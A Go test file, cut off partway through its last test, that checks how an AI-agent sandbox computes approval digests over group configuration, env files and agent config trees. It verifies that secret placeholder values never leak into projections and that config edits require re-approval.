package projecttrust

import (
	"crypto/sha256"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"github.com/inoio/agents-sandbox/internal/agent"
	"github.com/inoio/agents-sandbox/internal/configpaths"
	"github.com/inoio/agents-sandbox/internal/configpaths/configpathstest"
	"github.com/inoio/agents-sandbox/internal/configread"
	"github.com/inoio/agents-sandbox/internal/projectguard"
	"github.com/inoio/agents-sandbox/internal/sandbox/network"
	"github.com/inoio/agents-sandbox/internal/viperconfig"
)

func writeGroupFile(t *testing.T, groupDir, name, content string) {
	t.Helper()
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	require.NoError(t, os.WriteFile(filepath.Join(groupDir, name), []byte(content), 0o600))
}

// TestComputeGroupProjectsOnlyConsumedInputs pins that the group projection
// covers the launcher config, env, env.secret, and env.secret.yaml, never
// secret values, and ignores files the slice does not consume.
func TestComputeGroupProjectsOnlyConsumedInputs(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP_ENV=group-value\n")
	writeGroupFile(t, groupDir, configpaths.EnvSecretFileName, "LEGACY=legacy-secret@legacy.example\n")
	writeGroupFile(
		t,
		groupDir,
		configpaths.EnvSecretFileName+".yaml",
		"GROUP_SECRET:\n  value: super-secret-value\n  host: api.example\n",
	)
	writeGroupFile(t, groupDir, configpaths.DockerFileName, "FROM scratch\n")
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		"memory: 8G\nhome:\n  .profile: {source: dotfiles/profile, hook: startup}\n",
	)
	writeGroupFile(t, filepath.Join(groupDir, "opencode2"), "opencode-model.json", `{"model":"x"}`+"\n")
	writeGroupFile(t, filepath.Join(groupDir, "opencode"), "tui.json", `{"theme":"dark"}`+"\n")
	writeGroupFile(t, groupDir, "notes.txt", "unrelated\n")

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEmpty(t, projection.Inputs)
	for _, input := range projection.Inputs {
		require.Contains(
			t,
			[]InputKind{KindLauncherConfig, KindHomeManifest, KindEnv, KindSecrets, KindFile},
			input.Kind,
		)
		if input.Kind == KindLauncherConfig {
			require.Equal(t, filepath.Join(groupDir, "config.yaml"), input.Path)
			require.Contains(t, input.Entries, `memory: "8G"`)
			require.Contains(t, input.Entries, `home..profile.source: "dotfiles/profile"`)
			require.Contains(t, input.Entries, `home..profile.hook: "startup"`)
		}
	}
	manifest := inputAt(t, projection, filepath.Join(groupDir, "config.yaml"), KindHomeManifest)
	require.Equal(t, []string{`.profile ← "dotfiles/profile" hook="startup" root=false`}, manifest.Entries)
	for _, agentFile := range []struct {
		rel     string
		content string
	}{
		{"opencode2/opencode-model.json", `{"model":"x"}` + "\n"},
		{"opencode/tui.json", `{"theme":"dark"}` + "\n"},
	} {
		path := filepath.Join(groupDir, filepath.FromSlash(agentFile.rel))
		input := inputAt(t, projection, path, KindFile)
		require.Equal(t, []string{strings.TrimSuffix(agentFile.content, "\n")}, input.Entries)
		require.Equal(
			t,
			fmt.Sprintf("sha256:%x", sha256.Sum256([]byte(agentFile.content))),
			input.Digest,
		)
	}
	var lines []string
	for _, input := range projection.Inputs {
		lines = append(lines, input.Entries...)
	}
	rendered := strings.Join(lines, "\n")
	require.Contains(t, rendered, "GROUP_ENV=group-value")
	require.Contains(t, rendered, "GROUP_SECRET")
	require.Contains(t, rendered, `memory: "8G"`)
	require.NotContains(t, rendered, "super-secret-value")
	require.NotContains(t, rendered, "legacy-secret")
	require.NotContains(t, rendered, "FROM scratch")
	require.NotContains(t, rendered, "unrelated")
	require.False(t, hasInput(projection, filepath.Join(groupDir, "notes.txt")))
	require.False(t, hasInput(projection, filepath.Join(groupDir, configpaths.DockerFileName)))
}

func TestComputeGroupAgentConfigTreeChangesRequireApproval(t *testing.T) {
	for _, tc := range []struct {
		name         string
		mutate       func(t *testing.T, groupDir string)
		wantApproved bool
	}{
		{
			name:         "unchanged",
			mutate:       func(*testing.T, string) {},
			wantApproved: true,
		},
		{
			name: "changed content",
			mutate: func(t *testing.T, groupDir string) {
				writeGroupFile(
					t,
					filepath.Join(groupDir, "opencode2"),
					"opencode-model.json",
					`{"model":"other"}`+"\n",
				)
			},
		},
		{
			name: "added file",
			mutate: func(t *testing.T, groupDir string) {
				writeGroupFile(t, filepath.Join(groupDir, "opencode2"), "extra.json", `{}`+"\n")
			},
		},
		{
			name: "removed file",
			mutate: func(t *testing.T, groupDir string) {
				require.NoError(
					t,
					os.Remove(filepath.Join(groupDir, "opencode2", "opencode-model.json")),
				)
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
			writeGroupFile(
				t,
				filepath.Join(groupDir, "opencode2"),
				"opencode-model.json",
				`{"model":"x"}`+"\n",
			)
			initial, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			approval := toApproval(initial)
			require.True(t, Evaluate(initial, approval).Approved)

			tc.mutate(t, groupDir)
			current, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			require.Equal(t, tc.wantApproved, Evaluate(current, approval).Approved)
		})
	}
}

func TestComputeGroupProjectsMalformedAgentConfigAsContent(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	content := "{not valid json\n"
	writeGroupFile(t, filepath.Join(groupDir, "opencode2"), "opencode-model.json", content)

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	input := inputAt(t, projection, filepath.Join(groupDir, "opencode2", "opencode-model.json"), KindFile)
	require.Equal(t, []string{"{not valid json"}, input.Entries)
	require.Equal(t, fmt.Sprintf("sha256:%x", sha256.Sum256([]byte(content))), input.Digest)
}

// TestComputeGroupResolvesARootAgentConfigSymlink pins that a symlinked agent
// config dir at the group root is followed like the readers follow it, so its
// files are projected under the group path.
func TestComputeGroupResolvesARootAgentConfigSymlink(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	agentDir := filepath.Join(groupDir, "opencode2")
	shared := filepath.Join(t.TempDir(), "shared-opencode2")
	writeGroupFile(t, shared, "opencode-model.json", `{"model":"x"}`+"\n")
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	require.NoError(t, os.Symlink(shared, agentDir))

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	linked := inputAt(t, projection, filepath.Join(agentDir, "opencode-model.json"), KindFile)
	require.Equal(t, []string{`{"model":"x"}`}, linked.Entries)
	require.False(t, hasInput(projection, filepath.Join(shared, "opencode-model.json")))
}

// TestComputeGroupRootSymlinkToNonDirectory pins the root-link fallback: a link
// to a regular file stays as spelled and projects that file, while a link loop
// fails to read like any other unreadable input.
func TestComputeGroupRootSymlinkToNonDirectory(t *testing.T) {
	t.Run("file", func(t *testing.T) {
		groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
		agentDir := filepath.Join(groupDir, "opencode2")
		target := filepath.Join(t.TempDir(), "not-a-dir")
		writeGroupFile(t, filepath.Dir(target), filepath.Base(target), `{"model":"x"}`+"\n")
		require.NoError(t, os.MkdirAll(groupDir, 0o750))
		require.NoError(t, os.Symlink(target, agentDir))

		projection, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		input := inputAt(t, projection, agentDir, KindFile)
		require.Equal(t, []string{`{"model":"x"}`}, input.Entries)
	})

	t.Run("loop", func(t *testing.T) {
		groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
		require.NoError(t, os.MkdirAll(groupDir, 0o750))
		require.NoError(t, os.Symlink("opencode2", filepath.Join(groupDir, "opencode2")))

		_, err := ComputeGroup(groupDir, "")
		require.Error(t, err)
	})
}

// TestComputeGroupSkipsDirectorySymlinksInAgentConfigTree pins that a
// directory symlink inside a group agent config tree is skipped like the
// provisioning readers skip it, while a regular-file symlink stays approved by
// its target's content and a dangling symlink is ignored as absent.
func TestComputeGroupSkipsDirectorySymlinksInAgentConfigTree(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	agentDir := filepath.Join(groupDir, "opencode2")
	shared := filepath.Join(t.TempDir(), "shared-skills")
	writeGroupFile(t, shared, "skill.md", "shared skill\n")
	writeGroupFile(t, agentDir, "opencode-model.json", `{"model":"x"}`+"\n")
	require.NoError(t, os.Symlink(shared, filepath.Join(agentDir, "skills")))
	link := filepath.Join(agentDir, "model-link.json")
	require.NoError(t, os.Symlink(filepath.Join(agentDir, "opencode-model.json"), link))
	dangling := filepath.Join(agentDir, "dangling.json")
	require.NoError(t, os.Symlink(filepath.Join(agentDir, "missing.json"), dangling))

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.False(t, hasInput(projection, filepath.Join(agentDir, "skills")))
	require.False(t, hasInput(projection, filepath.Join(agentDir, "skills", "skill.md")))
	require.True(t, hasInput(projection, filepath.Join(agentDir, "opencode-model.json")))
	require.False(t, hasInput(projection, dangling))
	linked := inputAt(t, projection, link, KindFile)
	require.Equal(t, []string{`{"model":"x"}`}, linked.Entries)
}

// TestComputeGroupRejectsUnreadableAgentConfigFile pins that an unreadable
// file under a group agent config tree fails ComputeGroup rather than being
// skipped as an absent input.
func TestComputeGroupRejectsUnreadableAgentConfigFile(t *testing.T) {
	t.Run("non-regular file", func(t *testing.T) {
		groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
		agentDir := filepath.Join(groupDir, "opencode2")
		require.NoError(t, os.MkdirAll(agentDir, 0o750))
		link := filepath.Join(agentDir, "opencode-model.json")
		require.NoError(t, os.Symlink("/dev/zero", link))

		_, err := ComputeGroup(groupDir, "")
		require.Error(t, err)
		require.ErrorIs(t, err, errNotRegularFile)
	})

	t.Run("unreadable file", func(t *testing.T) {
		if os.Geteuid() == 0 {
			t.Skip("root can read a file without read permission")
		}
		groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
		agentDir := filepath.Join(groupDir, "opencode2")
		path := filepath.Join(agentDir, "opencode-model.json")
		writeGroupFile(t, agentDir, "opencode-model.json", `{"model":"x"}`+"\n")
		require.NoError(t, os.Chmod(path, 0o000))
		t.Cleanup(func() { _ = os.Chmod(path, 0o600) })

		_, err := ComputeGroup(groupDir, "")
		require.Error(t, err)
		require.ErrorIs(t, err, fs.ErrPermission)
	})
}

// TestComputeGroupTreatsWorkspaceSecretHomeSourcesAsDigestOnly pins that a
// guest-writable group home source pointing directly or through a symlink at
// the workspace project layer's secret files never projects its value lines.
func TestComputeGroupTreatsWorkspaceSecretHomeSourcesAsDigestOnly(t *testing.T) {
	const secretValue = "sk-super-secret-group-source"
	workspaceRoot := t.TempDir()
	workspaceConfig := filepath.Join(workspaceRoot, configpaths.ProjectConfigDir)
	workspaceSecret := filepath.Join(workspaceConfig, configpaths.EnvSecretFileName+".yaml")
	writeGroupFile(t, workspaceConfig, configpaths.EnvSecretFileName+".yaml",
		"API_KEY:\n  value: "+secretValue+"\n  host: api.example\n")

	for _, tc := range []struct {
		name   string
		source func(t *testing.T, groupDir string) string
	}{
		{
			name:   "direct workspace secret path",
			source: func(*testing.T, string) string { return workspaceSecret },
		},
		{
			name: "symlink alias to workspace secret",
			source: func(t *testing.T, groupDir string) string {
				t.Helper()
				require.NoError(t, os.MkdirAll(groupDir, 0o750))
				link := filepath.Join(groupDir, "secret-link.yaml")
				require.NoError(t, os.Symlink(workspaceSecret, link))
				return link
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			source := tc.source(t, groupDir)
			writeGroupFile(t, groupDir, "config.yaml",
				"home:\n  .profile: {source: "+source+", hook: startup}\n")

			projection, err := ComputeGroup(groupDir, workspaceRoot)
			require.NoError(t, err)
			input := inputAt(t, projection, source, KindFile)
			require.Len(t, input.Entries, 1)
			require.True(t, strings.HasPrefix(input.Entries[0], "sha256:"), "entries = %q", input.Entries)
			require.NotContains(t, input.Entries[0], secretValue)
			var rendered []string
			for _, projected := range projection.Inputs {
				rendered = append(rendered, projected.Entries...)
			}
			require.NotContains(t, strings.Join(rendered, "\n"), secretValue)
		})
	}
}

// TestComputeGroupTreatsSiblingProjectSecretHomeSourcesAsDigestOnly pins that
// a group home source under the group root pointing at a sibling project's
// secret file, directly or through a symlink, never projects its value lines.
func TestComputeGroupTreatsSiblingProjectSecretHomeSourcesAsDigestOnly(t *testing.T) {
	const secretValue = "sk-super-secret-sibling-source"
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	groupRoot := filepath.Join(base, "group")
	groupDir := filepath.Join(groupRoot, configpaths.ProjectConfigDir)
	siblingConfig := filepath.Join(groupRoot, "project-b", configpaths.ProjectConfigDir)
	siblingSecret := filepath.Join(siblingConfig, configpaths.EnvSecretFileName+".yaml")
	writeGroupFile(t, siblingConfig, configpaths.EnvSecretFileName+".yaml",
		"API_KEY:\n  value: "+secretValue+"\n  host: api.example.com\n")

	for _, tc := range []struct {
		name   string
		source string
	}{
		{name: "direct sibling secret path", source: siblingSecret},
		{name: "relative sibling secret path", source: "../project-b/" + configpaths.ProjectConfigDir + "/" + configpaths.EnvSecretFileName + ".yaml"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			writeGroupFile(t, groupDir, "config.yaml",
				"home:\n  .profile: {source: "+tc.source+", hook: startup}\n")
			projection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			input := inputAt(t, projection, siblingSecret, KindFile)
			require.Len(t, input.Entries, 1)
			require.True(t, strings.HasPrefix(input.Entries[0], "sha256:"), "entries = %q", input.Entries)
			require.NotContains(t, input.Entries[0], secretValue)
			var rendered []string
			for _, projected := range projection.Inputs {
				rendered = append(rendered, projected.Entries...)
			}
			require.NotContains(t, strings.Join(rendered, "\n"), secretValue)
		})
	}

	t.Run("symlink alias to sibling secret", func(t *testing.T) {
		require.NoError(t, os.MkdirAll(groupDir, 0o750))
		link := filepath.Join(groupDir, "secret-link.yaml")
		require.NoError(t, os.Symlink(siblingSecret, link))
		writeGroupFile(t, groupDir, "config.yaml",
			"home:\n  .profile: {source: secret-link.yaml, hook: startup}\n")
		projection, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		input := inputAt(t, projection, link, KindFile)
		require.Len(t, input.Entries, 1)
		require.True(t, strings.HasPrefix(input.Entries[0], "sha256:"), "entries = %q", input.Entries)
		var rendered []string
		for _, projected := range projection.Inputs {
			rendered = append(rendered, projected.Entries...)
		}
		require.NotContains(t, strings.Join(rendered, "\n"), secretValue)
	})
}

// TestComputeGroupGatesSiblingProjectHomeSourceUnderGroupRoot pins that a
// group home source under the group root but outside the group config dir and
// the current workspace is still gated by content and keyed as shared group
// input, so editing it in a sibling project requires approval.
func TestComputeGroupGatesSiblingProjectHomeSourceUnderGroupRoot(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	groupRoot := filepath.Join(base, "group")
	groupDir := filepath.Join(groupRoot, configpaths.ProjectConfigDir)
	projectA := filepath.Join(groupRoot, "project-a")
	projectB := filepath.Join(groupRoot, "project-b")
	require.NoError(t, os.MkdirAll(projectA, 0o750))
	require.NoError(t, os.MkdirAll(projectB, 0o750))
	script := filepath.Join(projectB, "hook.sh")
	writeFile(t, script, "echo v1\n")
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		"home:\n  .hook: {source: \"../project-b/hook.sh\", hook: startup}\n",
	)

	projection, err := ComputeGroup(groupDir, projectA)
	require.NoError(t, err)
	input := inputAt(t, projection, script, KindFile)
	require.Equal(t, []string{"echo v1"}, input.Entries)
	require.Contains(t, projection.groupHomeSources, script)
	require.NotContains(t, projection.groupWorkspaceSources, script)
	approval := toApproval(projection)

	writeFile(t, script, "echo v2\n")
	changed, err := ComputeGroup(groupDir, projectA)
	require.NoError(t, err)
	require.False(t, Evaluate(changed, approval).Approved)
}

// TestGroupSettingEntriesSortsRawKeysAheadOfResolvedValues pins that the raw-key
// entries and the resolved entries share one sorted list.
func TestGroupSettingEntriesSortsRawKeysAheadOfResolvedValues(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "zzz: 1\n")

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.Equal(t, []string{`raw-key ["zzz"]: 1`, "zzz: 1"}, launcherConfigEntries(projection))
}

func TestComputeGroupRejectsMalformedLauncherConfig(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "memory: [unclosed\n")

	_, err := ComputeGroup(groupDir, "")
	require.Error(t, err)
}

// TestComputeGroupRejectsNonFiniteLauncherConfigValues pins that a group file
// with a non-finite value in a list is refused rather than projected with an
// empty raw value that lets a later list change reuse the approval digest.
func TestComputeGroupRejectsNonFiniteLauncherConfigValues(t *testing.T) {
	for name, content := range map[string]string{
		"config.yaml":  "network:\n  egress-deny:\n    - .nan\n    - evil.example\n",
		"config.json5": "{network: {'egress-deny': [NaN, 'evil.example']}}\n",
	} {
		t.Run(name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, name, content)

			_, err := ComputeGroup(groupDir, "")
			require.Error(t, err)
			require.Contains(t, err.Error(), name)
		})
	}
}

// TestGroupApprovalBindsEmptyMappingLauncherSetting pins that adding an empty
// mapping to a group config changes the approval digest even though viper's
// settings view omits it, binding the policy change that replaces an inherited
// egress deny list.
func TestGroupApprovalBindsEmptyMappingLauncherSetting(t *testing.T) {
	groupDir, cp := realGroupLauncherConfigFixture(t, "network:\n  egress-deny:\n    - evil.example\n")
	writeGroupFile(t, groupDir, "config.yaml", "cpus: 4\n")

	initial, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	approval := toApproval(initial)
	require.True(t, Evaluate(initial, approval).Approved)
	require.Equal(t, []string{"evil.example"}, resolverEgressDeny(t, cp))

	writeGroupFile(t, groupDir, "config.yaml", "cpus: 4\nnetwork:\n  egress-deny: {}\n")
	changed, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEqual(t, initial.Digest(), changed.Digest())
	require.False(t, Evaluate(changed, approval).Approved)
	require.Contains(t, launcherConfigEntries(changed), `raw-key ["network","egress-deny"]: {}`)
	require.Empty(t, resolverEgressDeny(t, cp))
}

func resolverEgressDeny(t *testing.T, cp configpaths.ConfigPaths) []string {
	t.Helper()
	resolver, err := viperconfig.NewResolver(nil, cp, "")
	require.NoError(t, err)
	return resolver.Config().Network.EgressDeny
}

// TestComputeGroupRejectsCaseCollidingLauncherConfigKeys pins that a group
// config whose sibling keys fold together under viper's lowercasing fails the
// projection instead of letting approval and resolution disagree on which one
// wins.
func TestComputeGroupRejectsCaseCollidingLauncherConfigKeys(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		"NETWORK:\n  profile: none\nNetwork:\n  profile: public\n",
	)

	_, err := ComputeGroup(groupDir, "")
	require.Error(t, err)
	require.Contains(t, err.Error(), "config.yaml")
	require.Contains(t, err.Error(), `"NETWORK"`)
	require.Contains(t, err.Error(), `"Network"`)
	require.Contains(t, err.Error(), `normalize to "network"`)
}

// TestGroupApprovalBindsExplicitNullLauncherSettings pins that adding or
// changing an explicit-null key changes the group projection digest, requires
// approval, and is refused by the guard read until re-approved.
func TestGroupApprovalBindsExplicitNullLauncherSettings(t *testing.T) {
	for _, tc := range []struct {
		name         string
		beforeConfig string
		after        string
		wantEntry    string
	}{
		{
			name:      "env-only group gains a null-only config",
			after:     "memory: null\n",
			wantEntry: "memory: null",
		},
		{
			name:         "existing config gains a null key",
			beforeConfig: "memory: 8G\n",
			after:        "memory: 8G\ntmp-size: null\n",
			wantEntry:    "tmp-size: null",
		},
		{
			name:         "existing config changes a value to null",
			beforeConfig: "memory: 8G\n",
			after:        "memory: null\n",
			wantEntry:    "memory: null",
		},
		{
			name:         "nested value beside a literal null changes",
			beforeConfig: "network.profile: null\nnetwork:\n  profile: none\n",
			after:        "network.profile: null\nnetwork:\n  profile: public\n",
			wantEntry:    `network.profile: "public"`,
		},
		{
			name:         "literal null clearing effect removed beside nested value",
			beforeConfig: "network.profile: null\nnetwork:\n  profile: none\n",
			after:        "network:\n  profile: none\n",
			wantEntry:    `network.profile: "none"`,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
			if tc.beforeConfig != "" {
				writeGroupFile(t, groupDir, "config.yaml", tc.beforeConfig)
			}
			initial, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			approval := toApproval(initial)
			require.True(t, Evaluate(initial, approval).Approved)

			t.Cleanup(projectguard.Install(nil, nil))
			GuardLayers(GroupGuardLayer(groupDir, initial))

			writeGroupFile(t, groupDir, "config.yaml", tc.after)
			changed, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			require.NotEqual(t, initial.Digest(), changed.Digest())
			require.False(t, Evaluate(changed, approval).Approved)

			var entries []string
			for _, input := range changed.Inputs {
				if input.Kind == KindLauncherConfig {
					entries = append(entries, input.Entries...)
				}
			}
			require.Contains(t, entries, tc.wantEntry)

			_, err = projectguard.ReadFile(filepath.Join(groupDir, "config.yaml"), os.ReadFile)
			require.ErrorIs(t, err, projectguard.ErrNotApproved)
		})
	}
}

// TestGroupApprovalBindsResolvedLeafBesideAncestorAndLiteralNull pins that an
// explicit null ancestor and a deeper literal null do not wipe the resolved
// leaf from the group projection: the projection keeps both the resolved value
// and the null, and changing the nested value still changes the digest and
// requires re-approval.
func TestGroupApprovalBindsResolvedLeafBesideAncestorAndLiteralNull(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	const before = "agents: null\nagents.pi:\n  network:\n    profile: none\nagents.pi.network.profile: null\n"
	const after = "agents: null\nagents.pi:\n  network:\n    profile: public\nagents.pi.network.profile: null\n"
	writeGroupFile(t, groupDir, "config.yaml", before)

	initial, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	approval := toApproval(initial)
	require.True(t, Evaluate(initial, approval).Approved)
	entries := launcherConfigEntries(initial)
	require.Contains(t, entries, `agents.pi.network.profile: "none"`)
	require.Contains(t, entries, "agents.pi.network.profile: null")
	require.Contains(t, entries, "agents: null")

	writeGroupFile(t, groupDir, "config.yaml", after)
	changed, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEqual(t, initial.Digest(), changed.Digest())
	require.False(t, Evaluate(changed, approval).Approved)
	changedEntries := launcherConfigEntries(changed)
	require.Contains(t, changedEntries, `agents.pi.network.profile: "public"`)
	require.Contains(t, changedEntries, "agents.pi.network.profile: null")
}

// TestGroupApprovalBindsLauncherConfigKeyShape pins that the group projection
// records literal dotted key shape: rewriting a nested group key to a literal
// dotted key (including a literal null) changes the digest and requires
// re-approval even though the resolved entries are identical, while project
// projections keep the same entries.
func TestGroupApprovalBindsLauncherConfigKeyShape(t *testing.T) {
	for _, tc := range []struct {
		name               string
		nested             string
		literal            string
		wantNestedEntries  []string
		wantLiteralEntries []string
	}{
		{
			name:               "value",
			nested:             "network:\n  profile: public\n",
			literal:            "network.profile: public\n",
			wantNestedEntries:  []string{`network.profile: "public"`, `raw-key ["network","profile"]: "public"`},
			wantLiteralEntries: []string{`network.profile: "public"`, `raw-key ["network.profile"]: "public"`},
		},
		{
			name:               "literal null",
			nested:             "network:\n  profile: null\n",
			literal:            "network.profile: null\n",
			wantNestedEntries:  []string{"network.profile: null", `raw-key ["network","profile"]: null`},
			wantLiteralEntries: []string{"network.profile: null", `raw-key ["network.profile"]: null`},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, "config.yaml", tc.nested)
			nestedProjection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			require.Equal(t, tc.wantNestedEntries, launcherConfigEntries(nestedProjection))
			approval := toApproval(nestedProjection)

			writeGroupFile(t, groupDir, "config.yaml", tc.literal)
			literalProjection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			require.NotEqual(t, nestedProjection.Digest(), literalProjection.Digest())
			require.False(t, Evaluate(literalProjection, approval).Approved)
			require.Equal(t, tc.wantLiteralEntries, launcherConfigEntries(literalProjection))
		})
	}
}

// TestGroupApprovalBindsShadowedRawLeaf pins that a group leaf shadowed by a
// literal key still changes the approval digest when only the shadowed nested
// value changes, so a file edit cannot change resolution without re-approval.
func TestGroupApprovalBindsShadowedRawLeaf(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	const before = "network.profile: none\nnetwork:\n  profile: none\n"
	const after = "network.profile: none\nnetwork:\n  profile: public\n"
	writeGroupFile(t, groupDir, "config.yaml", before)

	initial, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	approval := toApproval(initial)
	require.True(t, Evaluate(initial, approval).Approved)
	require.Contains(t, launcherConfigEntries(initial), `raw-key ["network","profile"]: "none"`)

	writeGroupFile(t, groupDir, "config.yaml", after)
	changed, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEqual(t, initial.Digest(), changed.Digest())
	require.False(t, Evaluate(changed, approval).Approved)
	require.Contains(t, launcherConfigEntries(changed), `raw-key ["network","profile"]: "public"`)
}

// TestGroupApprovalDistinguishesLiteralAndNestedRawLeaves pins that the same
// dotted key spelled literally or nested projects distinct raw-key entries and
// digests, so the two shapes cannot alias in the group approval.
func TestGroupApprovalDistinguishesLiteralAndNestedRawLeaves(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "network:\n  observe:\n    skip-upstream-verify: true\n")
	nested, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.Contains(
		t,
		launcherConfigEntries(nested),
		`raw-key ["network","observe","skip-upstream-verify"]: true`,
	)
	require.NotContains(
		t,
		launcherConfigEntries(nested),
		`raw-key ["network.observe.skip-upstream-verify"]: true`,
	)

	writeGroupFile(t, groupDir, "config.yaml", "network.observe.skip-upstream-verify: true\n")
	literal, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.Contains(
		t,
		launcherConfigEntries(literal),
		`raw-key ["network.observe.skip-upstream-verify"]: true`,
	)
	require.NotContains(
		t,
		launcherConfigEntries(literal),
		`raw-key ["network","observe","skip-upstream-verify"]: true`,
	)
	require.NotEqual(t, nested.Digest(), literal.Digest())
}

// TestGroupApprovalBindsLiteralNullThatClearsLowerLiteralKey pins the full
// two-layer scenario: the generic layer's literal dotted key wins when the
// group only has a nested value, while the group's literal null clears it so
// the nested group value resolves. Removing that null changes the group
// projection digest, requires re-approval, and switches resolution to public.
func realGroupLauncherConfigFixture(t *testing.T, genericConfig string) (string, configpaths.ConfigPaths) {
	t.Helper()
	t.Setenv("AGENTS_SANDBOX_NETWORK_PROFILE", "")
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	configpathstest.WithRealConfigPaths(t)
	homePath, err := configpaths.Get().UserHomeDir()
	require.NoError(t, err)
	home, err := filepath.EvalSymlinks(homePath)
	require.NoError(t, err)
	groupDir := filepath.Join(home, "group", configpaths.ProjectConfigDir)
	projectRoot := filepath.Join(home, "group", "project")
	for _, dir := range []string{groupDir, filepath.Join(projectRoot, configpaths.ProjectConfigDir)} {
		require.NoError(t, os.MkdirAll(dir, 0o750))
	}
	t.Chdir(projectRoot)
	configpathstest.WithWorkspaceRootLocator(t, func(string) (string, bool) {
		return projectRoot, true
	})
	cp := configpaths.Get()
	require.NoError(t, os.MkdirAll(cp.UserConfigDir(), 0o750))
	require.NoError(t, os.WriteFile(
		filepath.Join(cp.UserConfigDir(), "config.yaml"),
		[]byte(genericConfig),
		0o600,
	))
	return groupDir, cp
}

func resolverNetworkProfiles(t *testing.T, cp configpaths.ConfigPaths) []network.Profile {
	t.Helper()
	resolver, err := viperconfig.NewResolver(nil, cp, "")
	require.NoError(t, err)
	return resolver.Config().Network.Effective().Profiles
}

func launcherConfigEntries(projection Projection) []string {
	var entries []string
	for _, input := range projection.Inputs {
		if input.Kind == KindLauncherConfig {
			entries = append(entries, input.Entries...)
		}
	}
	return entries
}

func TestGroupApprovalBindsLiteralNullThatClearsLowerLiteralKey(t *testing.T) {
	groupDir, cp := realGroupLauncherConfigFixture(t, "network.profile: public\n")
	writeGroupFile(t, groupDir, "config.yaml", "network.profile: null\nnetwork:\n  profile: none\n")

	initial, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	approval := toApproval(initial)
	require.True(t, Evaluate(initial, approval).Approved)
	entries := launcherConfigEntries(initial)
	require.Contains(t, entries, `network.profile: "none"`)
	require.Contains(t, entries, "network.profile: null")
	require.Equal(t, []network.Profile{network.ProfileNone}, resolverNetworkProfiles(t, cp))

	writeGroupFile(t, groupDir, "config.yaml", "network:\n  profile: none\n")
	changed, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEqual(t, initial.Digest(), changed.Digest())
